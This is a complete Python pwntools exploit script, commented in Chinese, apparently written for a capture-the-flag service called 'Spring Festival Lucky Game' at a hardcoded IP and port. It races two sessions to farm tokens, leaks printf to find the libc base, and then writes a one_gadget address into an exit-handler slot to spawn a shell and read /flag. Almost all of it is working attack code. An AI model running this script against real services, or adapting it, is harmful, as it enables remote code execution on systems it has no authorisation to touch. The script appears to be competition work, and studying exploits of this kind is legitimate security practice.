#!/usr/bin/env python3
"""
修复说明（来自 GDB 现场分析）:
  - 触发点 `call *(%rbx)` 是原生调用，无 PTR_MANGLE 保护
  - 之前失败原因: gadget 0xebcf1 要求 rdx==0，但 GDB 显示 rdx=1
  - GDB 显示 rcx=0，所以换用 0xebc81 (要求 rcx==0) 即可
  - 目标地址 0x2169F8 保持不变（已由 GDB 验证）
"""

import argparse
import re
import time
from typing import Optional, Tuple
from pwn import ELF, context, p64, remote, log

HOST = "202.112.238.82"
PORT  = 33620
TARGET = 0x23333333

TOKEN_RE = re.compile(br"You now have (\d+) fortune tokens")


# ═══════════════════════════════════════════════════════
#  基础工具
# ═══════════════════════════════════════════════════════

def parse_token(buf: bytes) -> Optional[int]:
    m = TOKEN_RE.findall(buf)
    return int(m[-1]) if m else None


def login(io, user: bytes, pw: bytes) -> int:
    io.recvuntil(b"nickname:")
    io.sendline(user)
    io.recvuntil(b"passphrase:")
    io.sendline(pw)
    menu = io.recvuntil(b"> ")
    tok = parse_token(menu)
    if tok is None:
        raise RuntimeError("无法解析 token")
    return tok


def open_session(host, port, user, pw, timeout=8):
    io = remote(host, port, timeout=timeout)
    return io, login(io, user, pw)


def graceful_exit(io):
    try:
        io.sendline(b"3")
        io.recv(timeout=0.5)
    except Exception:
        pass


def claim_gift_and_leak(io) -> int:
    io.sendline(b"2")
    data = io.recvuntil(b"!!!", timeout=8)
    m = re.search(br"printf @ (0x[0-9a-fA-F]+)", data)
    if not m:
        raise RuntimeError("未找到 printf leak")
    return int(m.group(1), 16)


def send_write(io, target: int, payload: bytes) -> None:
    io.recvuntil(b"Lucky address:")
    io.sendline(hex(target).encode())
    io.recvuntil(b"Firecracker payload:")
    io.send(payload.ljust(0x38, b"\x00"))


# ═══════════════════════════════════════════════════════
#  Token 刷分
# ═══════════════════════════════════════════════════════

def play_round(io) -> Tuple[bool, int]:
    io.sendline(b"1")
    io.recvuntil(b"> ")
    io.sendline(b"1")
    out = io.recvuntil(b"> ", timeout=6)
    win = b"Jackpot" in out or b"Perfect" in out or b"doubled" in out
    tok = parse_token(out)
    if tok is None:
        raise RuntimeError("round 后无法解析 token")
    return win, tok


def restore_token(io) -> int:
    io.sendline(b"2")
    out = io.recvuntil(b"> ")
    return parse_token(out)


def resync(host, port, user, pw, a=None, b=None):
    for c in [a, b]:
        if c:
            try: graceful_exit(c); c.close()
            except: pass
    a, ta = open_session(host, port, user, pw)
    b, tb = open_session(host, port, user, pw)
    if ta == tb:
        return a, b, ta
    if ta >= tb:
        restore_token(a)
    else:
        restore_token(b)
    for c in [a, b]:
        try: graceful_exit(c); c.close()
        except: pass
    a, ta = open_session(host, port, user, pw)
    b, tb = open_session(host, port, user, pw)
    return a, b, ta


def farm(host, port, user, pw, target, max_rounds=50000):
    a, b, tok = resync(host, port, user, pw)
    log.info(f"起始 token = {tok}")
    r = 0
    while tok < target and r < max_rounds:
        r += 1
        try:
            win, new_tok = play_round(a)
        except EOFError:
            a, b, tok = resync(host, port, user, pw, a, b)
            continue

        if win:
            tok = new_tok
            log.info(f"round {r}: 赢 → {tok}")
            try: graceful_exit(b); b.close()
            except: pass
            b, _ = open_session(host, port, user, pw)
        else:
            tok = restore_token(b)
            log.info(f"round {r}: 输 → 恢复 → {tok}")
            try: graceful_exit(a); a.close()
            except: pass
            a, _ = open_session(host, port, user, pw)

    return a, b, tok


# ═══════════════════════════════════════════════════════
#  核心 Exploit（修正版）
# ═══════════════════════════════════════════════════════

def exploit(io, libc: ELF, printf_offset: int):
    """
    根据 GDB 分析的修正版：
      call *(%rbx)  →  无 PTR_MANGLE
      rdx = 1       →  0xebcf1 失败
      rcx = 0       →  0xebc81 满足约束 ✓
    """
    gadget_candidates = [
        (0xebc81, "rcx==0"),         # GDB 确认 rcx=0 ✓  首选
        (0xebcf5, "[rbp-0x48]==0"),  # 次选
        (0x50a37, "[rsp+0x70]==0"),  # 备选
        (0x50a3b, "[rsp+0x50]==0"),  # 备选
    ]

    printf_leak = claim_gift_and_leak(io)
    libc.address = printf_leak - printf_offset

    target = libc.address + 0x2169F8

    log.info(f"printf leak = {hex(printf_leak)}")
    log.info(f"libc base   = {hex(libc.address)}")
    log.info(f"write 目标  = {hex(target)}")

    gadget_offset, constraint = gadget_candidates[0]
    gadget = libc.address + gadget_offset

    log.info(f"gadget      = {hex(gadget)}  (约束: {constraint})")
    log.info("直接写入，无 PTR_MANGLE（call *(%rbx) 已由 GDB 确认）")

    # gadget 写入 slot0，后续清零防止迭代崩溃
    payload = p64(gadget) + p64(0) * 6
    send_write(io, target, payload)

    log.success("Payload 写入完成！等待 exit() 触发 shell...")
    time.sleep(0.5)

    io.sendline(b"cat /flag")
    io.sendline(b"id")
    io.interactive()


# ═══════════════════════════════════════════════════════
#  Main
# ═══════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(description="Spring Festival Lucky Game Exploit (修正版)")
    parser.add_argument("--host",          default=HOST)
    parser.add_argument("--port",          type=int, default=PORT)
    parser.add_argument("--user",          default="fku")
    parser.add_argument("--password",      default="fku")
    parser.add_argument("--libc",          default="./src/libc.so.6")
    parser.add_argument("--log",           default="info",
                        choices=["debug", "info", "warning", "error"])
    parser.add_argument("--printf-offset", type=lambda x: int(x, 16), default=0x606f0,
                        help="printf 在 libc 中的偏移（默认 0x606f0）")
    parser.add_argument("--race",          action="store_true", help="先刷 token 再 exploit")
    parser.add_argument("--max-rounds",    type=int, default=50000)
    args = parser.parse_args()

    context.arch      = "amd64"
    context.log_level = args.log

    libc = ELF(args.libc)
    user = args.user.encode()
    pw   = args.password.encode()

    if args.race:
        log.info("=== 刷 Token 模式 ===")
        a, b, tok = farm(args.host, args.port, user, pw, TARGET, args.max_rounds)
        if tok < TARGET:
            log.error(f"未能在 {args.max_rounds} 轮内达到目标 {hex(TARGET)}")
            return
        log.success(f"Token = {tok}，开始 exploit")
        io = a
    else:
        io, tok = open_session(args.host, args.port, user, pw)
        log.info(f"当前 token = {tok}")

    exploit(io, libc, args.printf_offset)


if __name__ == "__main__":
    main()